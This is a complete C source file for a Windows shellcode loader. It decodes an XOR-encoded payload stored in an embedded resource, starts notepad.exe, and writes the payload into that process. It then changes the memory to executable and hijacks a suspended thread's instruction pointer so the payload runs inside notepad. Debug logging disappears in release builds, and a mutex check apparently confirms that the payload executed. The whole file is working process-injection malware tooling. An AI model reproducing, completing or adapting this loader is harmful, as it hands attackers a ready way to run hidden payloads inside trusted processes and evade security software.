#include <stdio.h>
#include <windows.h>
#include <stdarg.h>
#include "native.h"

#ifdef _DEBUG

#define LOG_INFO(...)    LogMessage("INFO", __VA_ARGS__)
#define LOG_SUCCESS(...) LogMessage("SUCCESS", __VA_ARGS__)
#define LOG_WARNING(...) LogMessage("WARNING", __VA_ARGS__)
#define LOG_ERROR(...)   LogMessage("ERROR", __VA_ARGS__)

#else

#define LOG_INFO(...)
#define LOG_SUCCESS(...)
#define LOG_WARNING(...)
#define LOG_ERROR(...)

#endif

#ifdef _DEBUG

static void LogMessage(
    const char* level,
    const char* format,
    ...
)
{
    SYSTEMTIME st;
    GetLocalTime(&st);

    printf("[%02u:%02u:%02u.%03u] [%s] ",
        st.wHour,
        st.wMinute,
        st.wSecond,
        st.wMilliseconds,
        level);

    va_list args;
    va_start(args, format);
    vprintf(format, args);
    va_end(args);

    printf("\n");
    fflush(stdout);
}

#endif

#define IDR_PAYLOAD_BIN 101
#define XOR_KEY 0x67

INT main(VOID)
{
#ifdef _DEBUG
    setvbuf(stdout, NULL, _IONBF, 0);
#endif

    STARTUPINFOA                Si = { 0 };
    PROCESS_INFORMATION         Pi = { 0 };
    PVOID                       RemoteShellcode = { 0 };
    HWND                        hWnd = { 0 };
    DWORD                       OldProt = { 0 };
    SIZE_T                      Written = { 0 };
    INT                         Retries = { 0 };
    DWORD                       TargetTid = 0;
    HANDLE                      hTargetThread = NULL;
    CONTEXT                     Ctx = { 0 };

    /* Resource and Decryption variables */
    HRSRC                       hRes = NULL;
    HGLOBAL                     hResData = NULL;
    PBYTE                       PayloadResource = NULL;
    PBYTE                       DecryptedBuffer = NULL;
    DWORD                       PayloadSize = 0;

    /* Mutex check variables */
    HANDLE                      hMutex = NULL;
    const char* szMutexName = "Global\\verification-mutex";

#ifdef _DEBUG
    printf("[*] Thread Context Redirection (RX Section) - Mutex Verification\n\n");
#endif

    hRes = FindResourceA(
        NULL,
        MAKEINTRESOURCEA(IDR_PAYLOAD_BIN),
        RT_RCDATA
    );

    if (!hRes) {
        LOG_ERROR("FindResourceA failed (err=%lu)", GetLastError());
        goto Cleanup;
    }

    PayloadSize = SizeofResource(NULL, hRes);

    if (PayloadSize == 0) {
        LOG_ERROR("Resource is empty");
        goto Cleanup;
    }

    hResData = LoadResource(NULL, hRes);

    if (!hResData) {
        LOG_ERROR("LoadResource failed (err=%lu)", GetLastError());
        goto Cleanup;
    }

    PayloadResource = (PBYTE)LockResource(hResData);

    if (!PayloadResource) {
        LOG_ERROR("LockResource returned NULL");
        goto Cleanup;
    }

    DecryptedBuffer = (PBYTE)HeapAlloc(GetProcessHeap(), 0, PayloadSize);
    if (!DecryptedBuffer) {
        LOG_ERROR("HeapAlloc failed (err=%lu)", GetLastError());
        goto Cleanup;
    }

    for (DWORD i = 0; i < PayloadSize; i++) {
        DecryptedBuffer[i] = PayloadResource[i] ^ (BYTE)XOR_KEY;
    }
    LOG_SUCCESS("Decoded %lu bytes at %p (key 0x%02X)",
        PayloadSize, DecryptedBuffer, (unsigned int)XOR_KEY);

    Si.cb = sizeof(Si);
    if (!CreateProcessA("C:\\Windows\\System32\\notepad.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &Si, &Pi)) {
        LOG_ERROR("CreateProcessA failed (err=%lu)", GetLastError());
        goto Cleanup;
    }

    Sleep(2000);

    for (Retries = 0; Retries < 10; Retries++) {
        hWnd = FindWindowA("Notepad", NULL);
        if (hWnd) break;
        Sleep(500);
    }

    if (!hWnd) {
        LOG_WARNING("Target window not found; falling back to primary thread");
        TargetTid = Pi.dwThreadId;
    }
    else {
        DWORD WndPid = 0;
        TargetTid = GetWindowThreadProcessId(hWnd, &WndPid);
        LOG_INFO("hWnd=%p WndPid=%lu WndTid=%lu SpawnedPid=%lu SpawnedTid=%lu",
            hWnd,
            (unsigned long)WndPid,
            (unsigned long)TargetTid,
            (unsigned long)Pi.dwProcessId,
            (unsigned long)Pi.dwThreadId);
    }

    RemoteShellcode = VirtualAllocEx(Pi.hProcess, NULL, PayloadSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!RemoteShellcode) {
        LOG_ERROR("VirtualAllocEx failed (err=%lu)", GetLastError());
        goto Cleanup;
    }
    LOG_INFO("Mapped RW: %p (%zu bytes)", RemoteShellcode, (size_t)PayloadSize);

    Written = 0;
    if (!WriteProcessMemory(Pi.hProcess, RemoteShellcode, DecryptedBuffer, PayloadSize, &Written) ||
        Written != PayloadSize) {
        LOG_ERROR("WriteProcessMemory(payload) failed (%zu/%zu, err=%lu)",
            Written, (size_t)PayloadSize, GetLastError());
        goto Cleanup;
    }

    OldProt = 0;
    if (!VirtualProtectEx(Pi.hProcess, RemoteShellcode, PayloadSize, PAGE_EXECUTE_READ, &OldProt)) {
        LOG_ERROR("VirtualProtectEx(RX) failed (old=0x%lX, err=%lu)",
            (unsigned long)OldProt, GetLastError());
        goto Cleanup;
    }
    LOG_INFO("Mapped RX: %p (old=0x%lX)", RemoteShellcode, (unsigned long)OldProt);

    hTargetThread = OpenThread(
        THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_QUERY_LIMITED_INFORMATION,
        FALSE,
        TargetTid
    );
    if (!hTargetThread) {
        LOG_ERROR("OpenThread(%lu) failed (err=%lu)", (unsigned long)TargetTid, GetLastError());
        goto Cleanup;
    }

    if (SuspendThread(hTargetThread) == (DWORD)-1) {
        LOG_ERROR("SuspendThread failed (err=%lu)", GetLastError());
        goto Cleanup;
    }

    Ctx.ContextFlags = CONTEXT_CONTROL;
    if (!GetThreadContext(hTargetThread, &Ctx)) {
        LOG_ERROR("GetThreadContext failed (err=%lu)", GetLastError());
        ResumeThread(hTargetThread);
        goto Cleanup;
    }

#if defined(_WIN64)
    LOG_INFO("Thread %lu RIP before: 0x%llX -> 0x%llX",
        (unsigned long)TargetTid, (unsigned long long)Ctx.Rip, (unsigned long long)(ULONG_PTR)RemoteShellcode);
    Ctx.Rip = (DWORD64)(ULONG_PTR)RemoteShellcode;
#elif defined(_M_IX86) || defined(__i386__)
    LOG_INFO("Thread %lu EIP before: 0x%lX -> 0x%lX",
        (unsigned long)TargetTid, (unsigned long)Ctx.Eip, (unsigned long)(ULONG_PTR)RemoteShellcode);
    Ctx.Eip = (DWORD)(ULONG_PTR)RemoteShellcode;
#endif

    if (!SetThreadContext(hTargetThread, &Ctx)) {
        LOG_ERROR("SetThreadContext failed (err=%lu)", GetLastError());
        ResumeThread(hTargetThread);
        goto Cleanup;
    }

    if (ResumeThread(hTargetThread) == (DWORD)-1) {
        LOG_ERROR("ResumeThread failed (err=%lu)", GetLastError());
        goto Cleanup;
    }
    LOG_SUCCESS("Redirected thread %lu to RX region %p", (unsigned long)TargetTid, RemoteShellcode);

    for (int i = 0; i < 10; i++)
    {
        SetLastError(ERROR_SUCCESS);

        hMutex = OpenMutexA(
            SYNCHRONIZE,
            FALSE,
            szMutexName
        );

        if (hMutex)
        {
            LOG_SUCCESS("Mutex opened (%d/10)", i + 1);
            break;
        }

        DWORD ErrorCode = GetLastError();

        if (ErrorCode != ERROR_FILE_NOT_FOUND)
        {
            LOG_ERROR("OpenMutexA error: %lu", ErrorCode);
        }

        Sleep(1000);
    }

    if (!hMutex) {
        LOG_WARNING("Mutex not found: %s", szMutexName);
    }

Cleanup:

    if (hTargetThread) {
        CloseHandle(hTargetThread);
        hTargetThread = NULL;
    }

    if (hMutex) {
        CloseHandle(hMutex);
        hMutex = NULL;
    }

    if (DecryptedBuffer) {
        HeapFree(GetProcessHeap(), 0, DecryptedBuffer);
        DecryptedBuffer = NULL;
    }

    if (Pi.hProcess) {
        CloseHandle(Pi.hProcess);
        Pi.hProcess = NULL;
    }

    if (Pi.hThread) {
        CloseHandle(Pi.hThread);
        Pi.hThread = NULL;
    }

    return 0;
}